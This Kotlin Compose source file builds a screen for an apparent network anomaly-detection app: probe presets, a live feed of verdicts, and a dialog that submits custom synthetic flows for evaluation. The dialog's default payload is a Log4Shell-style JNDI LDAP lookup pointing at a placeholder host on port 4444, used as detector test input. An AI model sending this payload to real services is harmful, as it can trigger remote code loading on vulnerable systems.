package com.saki.telemetry.ui.screens

import androidx.compose.foundation.BorderStroke
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.ExperimentalLayoutApi
import androidx.compose.foundation.layout.FlowRow
import androidx.compose.foundation.layout.PaddingValues
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.height
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.layout.size
import androidx.compose.foundation.layout.width
import androidx.compose.foundation.lazy.LazyColumn
import androidx.compose.foundation.lazy.items
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.foundation.text.KeyboardOptions
import androidx.compose.material.icons.Icons
import androidx.compose.material.icons.rounded.Bolt
import androidx.compose.material.icons.rounded.DeleteSweep
import androidx.compose.material.icons.rounded.Radar
import androidx.compose.material.icons.rounded.Tune
import androidx.compose.material3.AlertDialog
import androidx.compose.material3.Button
import androidx.compose.material3.Card
import androidx.compose.material3.CardDefaults
import androidx.compose.material3.FilterChip
import androidx.compose.material3.FilterChipDefaults
import androidx.compose.material3.Icon
import androidx.compose.material3.IconButton
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.OutlinedButton
import androidx.compose.material3.OutlinedTextField
import androidx.compose.material3.Switch
import androidx.compose.material3.Text
import androidx.compose.material3.TextButton
import androidx.compose.material3.minimumInteractiveComponentSize
import androidx.compose.runtime.Composable
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.platform.testTag
import androidx.compose.ui.res.stringResource
import androidx.compose.ui.text.input.KeyboardType
import androidx.compose.ui.unit.dp
import com.saki.telemetry.R
import com.saki.telemetry.core.VaultSnapshot
import com.saki.telemetry.engine.FlowAnomalyVerdict
import com.saki.telemetry.ui.ProbePreset
import com.saki.telemetry.ui.components.VaultSecurityBanner
import com.saki.telemetry.ui.components.VerdictTelemetryCard
import com.saki.telemetry.ui.theme.LocalSakiColors

@OptIn(ExperimentalLayoutApi::class)
@Composable
fun NetworkScreen(
    vault: VaultSnapshot,
    liveFeed: List<FlowAnomalyVerdict>,
    onInjectPreset: (ProbePreset) -> Unit,
    onInjectCustomFlow: (
        sourceIp: String,
        destinationIp: String,
        destinationPort: Int,
        protocol: String,
        payloadText: String,
        synRate: Int,
        distinctPorts: Int,
        wifiTofMeters: Float,
        injectSensorNan: Boolean
    ) -> Unit,
    onRotateKeys: () -> Unit,
    onRestoreNominal: () -> Unit,
    onClearFeed: () -> Unit,
    onSelectVerdict: (FlowAnomalyVerdict) -> Unit,
    modifier: Modifier = Modifier
) {
    var showCustomProbeDialog by remember { mutableStateOf(false) }

    LazyColumn(
        modifier = modifier
            .fillMaxSize()
            .testTag("network_screen_list"),
        contentPadding = PaddingValues(horizontal = 16.dp, vertical = 12.dp),
        verticalArrangement = Arrangement.spacedBy(12.dp)
    ) {
        item(key = "vault_banner") {
            VaultSecurityBanner(
                vault = vault,
                onRotateKeys = onRotateKeys,
                onRestoreNominal = onRestoreNominal
            )
        }

        item(key = "probe_injector_card") {
            Card(
                shape = MaterialTheme.shapes.large,
                colors = CardDefaults.cardColors(
                    containerColor = MaterialTheme.colorScheme.surfaceContainer
                ),
                border = BorderStroke(1.dp, MaterialTheme.colorScheme.outline)
            ) {
                Column(modifier = Modifier.padding(14.dp)) {
                    Row(
                        modifier = Modifier.fillMaxWidth(),
                        horizontalArrangement = Arrangement.SpaceBetween,
                        verticalAlignment = Alignment.CenterVertically
                    ) {
                        Row(verticalAlignment = Alignment.CenterVertically) {
                            Icon(
                                imageVector = Icons.Rounded.Bolt,
                                contentDescription = null,
                                tint = MaterialTheme.colorScheme.primary,
                                modifier = Modifier.size(18.dp)
                            )
                            Spacer(modifier = Modifier.width(6.dp))
                            Text(
                                text = stringResource(R.string.probe_section_title),
                                style = MaterialTheme.typography.titleSmall,
                                color = MaterialTheme.colorScheme.onSurface
                            )
                        }

                        OutlinedButton(
                            onClick = { showCustomProbeDialog = true },
                            modifier = Modifier
                                .minimumInteractiveComponentSize()
                                .testTag("open_custom_probe_button"),
                            contentPadding = PaddingValues(horizontal = 12.dp, vertical = 6.dp)
                        ) {
                            Icon(
                                imageVector = Icons.Rounded.Tune,
                                contentDescription = stringResource(R.string.cd_custom_probe),
                                modifier = Modifier.size(15.dp)
                            )
                            Spacer(modifier = Modifier.width(6.dp))
                            Text(
                                text = stringResource(R.string.probe_custom_button),
                                style = MaterialTheme.typography.labelLarge
                            )
                        }
                    }

                    Spacer(modifier = Modifier.height(10.dp))
                    FlowRow(
                        horizontalArrangement = Arrangement.spacedBy(8.dp),
                        verticalArrangement = Arrangement.spacedBy(8.dp)
                    ) {
                        ProbePreset.entries.forEach { preset ->
                            val chipTint = when (preset.badge) {
                                "BASE" -> LocalSakiColors.current.baseline
                                "ELEV" -> LocalSakiColors.current.elevated
                                "CRIT" -> LocalSakiColors.current.critical
                                else -> LocalSakiColors.current.shtf
                            }
                            FilterChip(
                                selected = false,
                                onClick = { onInjectPreset(preset) },
                                modifier = Modifier
                                    .minimumInteractiveComponentSize()
                                    .testTag("probe_chip_${preset.name.lowercase()}"),
                                label = {
                                    Text(
                                        text = "${preset.label} [${preset.badge}]",
                                        style = MaterialTheme.typography.labelMedium
                                    )
                                },
                                colors = FilterChipDefaults.filterChipColors(
                                    containerColor = MaterialTheme.colorScheme.surfaceContainerHigh,
                                    labelColor = chipTint
                                ),
                                border = FilterChipDefaults.filterChipBorder(
                                    enabled = true,
                                    selected = false,
                                    borderColor = chipTint.copy(alpha = 0.4f)
                                )
                            )
                        }
                    }
                }
            }
        }

        item(key = "feed_header") {
            Row(
                modifier = Modifier.fillMaxWidth(),
                horizontalArrangement = Arrangement.SpaceBetween,
                verticalAlignment = Alignment.CenterVertically
            ) {
                Text(
                    text = "${stringResource(R.string.feed_section_title)} (${liveFeed.size})",
                    style = MaterialTheme.typography.titleMedium,
                    color = MaterialTheme.colorScheme.onSurface
                )
                if (liveFeed.isNotEmpty()) {
                    IconButton(
                        onClick = onClearFeed,
                        modifier = Modifier
                            .minimumInteractiveComponentSize()
                            .testTag("clear_live_feed_button")
                    ) {
                        Icon(
                            imageVector = Icons.Rounded.DeleteSweep,
                            contentDescription = stringResource(R.string.cd_clear_feed),
                            tint = MaterialTheme.colorScheme.onSurfaceVariant
                        )
                    }
                }
            }
        }

        if (liveFeed.isEmpty()) {
            item(key = "feed_empty") {
                Card(
                    shape = MaterialTheme.shapes.large,
                    colors = CardDefaults.cardColors(
                        containerColor = MaterialTheme.colorScheme.surfaceContainerLow
                    ),
                    border = BorderStroke(1.dp, MaterialTheme.colorScheme.outlineVariant)
                ) {
                    Column(
                        modifier = Modifier
                            .fillMaxWidth()
                            .padding(28.dp),
                        horizontalAlignment = Alignment.CenterHorizontally
                    ) {
                        Icon(
                            imageVector = Icons.Rounded.Radar,
                            contentDescription = null,
                            tint = MaterialTheme.colorScheme.primary,
                            modifier = Modifier.size(40.dp)
                        )
                        Spacer(modifier = Modifier.height(12.dp))
                        Text(
                            text = stringResource(R.string.feed_empty_title),
                            style = MaterialTheme.typography.titleMedium,
                            color = MaterialTheme.colorScheme.onSurface
                        )
                        Spacer(modifier = Modifier.height(6.dp))
                        Text(
                            text = stringResource(R.string.feed_empty_subtitle),
                            style = MaterialTheme.typography.bodySmall,
                            color = MaterialTheme.colorScheme.onSurfaceVariant
                        )
                    }
                }
            }
        } else {
            items(liveFeed, key = { "${it.flowId}_${it.evaluatedAtEpochMs}" }) { verdict ->
                VerdictTelemetryCard(
                    verdict = verdict,
                    onClick = { onSelectVerdict(verdict) }
                )
            }
        }
    }

    if (showCustomProbeDialog) {
        CustomProbeDialog(
            onDismiss = { showCustomProbeDialog = false },
            onSubmit = { src, dst, port, proto, payload, syn, ports, tof, sensorNan ->
                onInjectCustomFlow(src, dst, port, proto, payload, syn, ports, tof, sensorNan)
                showCustomProbeDialog = false
            }
        )
    }
}

@Composable
private fun CustomProbeDialog(
    onDismiss: () -> Unit,
    onSubmit: (String, String, Int, String, String, Int, Int, Float, Boolean) -> Unit
) {
    var srcIp by remember { mutableStateOf("10.0.4.77") }
    var dstIp by remember { mutableStateOf("10.0.1.15") }
    var portText by remember { mutableStateOf("4444") }
    var protocol by remember { mutableStateOf("TCP") }
    var payloadText by remember { mutableStateOf("POST /api \${jndi:ldap://198.51.100.9/a}") }
    var synRateText by remember { mutableStateOf("25") }
    var distinctPortsText by remember { mutableStateOf("1") }
    var wifiTofText by remember { mutableStateOf("8.5") }
    var injectSensorNan by remember { mutableStateOf(false) }

    AlertDialog(
        onDismissRequest = onDismiss,
        shape = RoundedCornerShape(20.dp),
        containerColor = MaterialTheme.colorScheme.surfaceContainer,
        title = {
            Text(
                text = "Custom Synthetic Flow Probe",
                style = MaterialTheme.typography.titleMedium
            )
        },
        text = {
            Column(verticalArrangement = Arrangement.spacedBy(8.dp)) {
                Row(horizontalArrangement = Arrangement.spacedBy(8.dp)) {
                    OutlinedTextField(
                        value = srcIp,
                        onValueChange = { srcIp = it },
                        label = { Text("Src IP") },
                        singleLine = true,
                        modifier = Modifier
                            .weight(1f)
                            .testTag("custom_src_ip_input")
                    )
                    OutlinedTextField(
                        value = portText,
                        onValueChange = { portText = it.filter { ch -> ch.isDigit() } },
                        label = { Text("Dst Port") },
                        singleLine = true,
                        keyboardOptions = KeyboardOptions(keyboardType = KeyboardType.Number),
                        modifier = Modifier
                            .weight(0.75f)
                            .testTag("custom_port_input")
                    )
                }
                OutlinedTextField(
                    value = payloadText,
                    onValueChange = { payloadText = it },
                    label = { Text("Payload Bytes (UTF-8)") },
                    maxLines = 3,
                    modifier = Modifier
                        .fillMaxWidth()
                        .testTag("custom_payload_input")
                )
                Row(horizontalArrangement = Arrangement.spacedBy(8.dp)) {
                    OutlinedTextField(
                        value = synRateText,
                        onValueChange = { synRateText = it.filter { ch -> ch.isDigit() } },
                        label = { Text("SYN/s") },
                        singleLine = true,
                        keyboardOptions = KeyboardOptions(keyboardType = KeyboardType.Number),
                        modifier = Modifier.weight(1f)
                    )
                    OutlinedTextField(
                        value = distinctPortsText,
                        onValueChange = { distinctPortsText = it.filter { ch -> ch.isDigit() } },
                        label = { Text("Ports") },
                        singleLine = true,
                        keyboardOptions = KeyboardOptions(keyboardType = KeyboardType.Number),
                        modifier = Modifier.weight(1f)
                    )
                    OutlinedTextField(
                        value = wifiTofText,
                        onValueChange = { wifiTofText = it },
                        label = { Text("Sim TOF m") },
                        singleLine = true,
                        keyboardOptions = KeyboardOptions(keyboardType = KeyboardType.Decimal),
                        modifier = Modifier.weight(1f)
                    )
                }
                Row(
                    modifier = Modifier.fillMaxWidth(),
                    horizontalArrangement = Arrangement.SpaceBetween,
                    verticalAlignment = Alignment.CenterVertically
                ) {
                    Text(
                        text = "Inject Sensor Float.NaN (Fault Sim)",
                        style = MaterialTheme.typography.bodySmall
                    )
                    Switch(
                        checked = injectSensorNan,
                        onCheckedChange = { injectSensorNan = it },
                        modifier = Modifier.testTag("custom_emf_nan_switch")
                    )
                }
            }
        },
        confirmButton = {
            Button(
                onClick = {
                    onSubmit(
                        srcIp,
                        dstIp,
                        portText.toIntOrNull() ?: 443,
                        protocol,
                        payloadText,
                        synRateText.toIntOrNull() ?: 4,
                        distinctPortsText.toIntOrNull() ?: 1,
                        wifiTofText.toFloatOrNull() ?: 6.5f,
                        injectSensorNan
                    )
                },
                modifier = Modifier
                    .minimumInteractiveComponentSize()
                    .testTag("submit_custom_probe_button")
            ) {
                Text("Evaluate Synthetic Flow")
            }
        },
        dismissButton = {
            TextButton(
                onClick = onDismiss,
                modifier = Modifier.minimumInteractiveComponentSize()
            ) {
                Text("Cancel")
            }
        }
    )
}
